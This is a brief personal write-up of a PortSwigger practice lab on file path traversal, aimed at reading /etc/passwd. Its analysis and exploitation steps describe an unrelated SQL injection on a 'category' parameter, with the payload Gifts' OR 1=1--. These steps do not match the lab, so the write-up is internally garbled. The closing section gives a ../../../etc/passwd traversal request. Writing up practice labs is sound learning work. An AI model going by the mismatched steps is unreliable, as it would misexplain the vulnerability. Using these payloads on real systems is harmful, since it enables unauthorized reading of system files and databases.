# Path traversal

**Lab: File path traversal, simple case**

* **DIFFICULTY**：Apprentice 
* **FINISH DATE**：2026-10-01
* **LINK**：https://portswigger.net/web-security/learning-paths/server-side-vulnerabilities-apprentice/path-traversal-apprentice/file-path-traversal/lab-simple

## 1. Goal
This lab contains a path traversal vulnerability in the display of product images.
To solve the lab, retrieve the contents of the /etc/passwd file.

## 2. Analysis
說明為什麼會發生這個漏洞？輸入點在哪裡？後端可能是如何處理這段輸入的？
* 觀察到網址參數 `category` 直接拼接進 SQL 查詢語句中。

## 3. Exploitation Steps
1. 開啟 Burp Suite 攔截 `/filter?category=Gifts` 的請求。
2. 在參數後方加上單引號 `'`，發現伺服器回傳 `500 Internal Server Error`，確認存在注入點。
3. 構造 Payload：`Gifts' OR 1=1--` 並進行 URL 編碼。
4. 送出封包，成功顯示未公開的商品，完成實驗。



## 4. Payload
### HTTP Request
```http
GET /image?filename=../../../etc/passwd HTTP/2
Host: YOUR-LAB-ID.web-security-academy.net
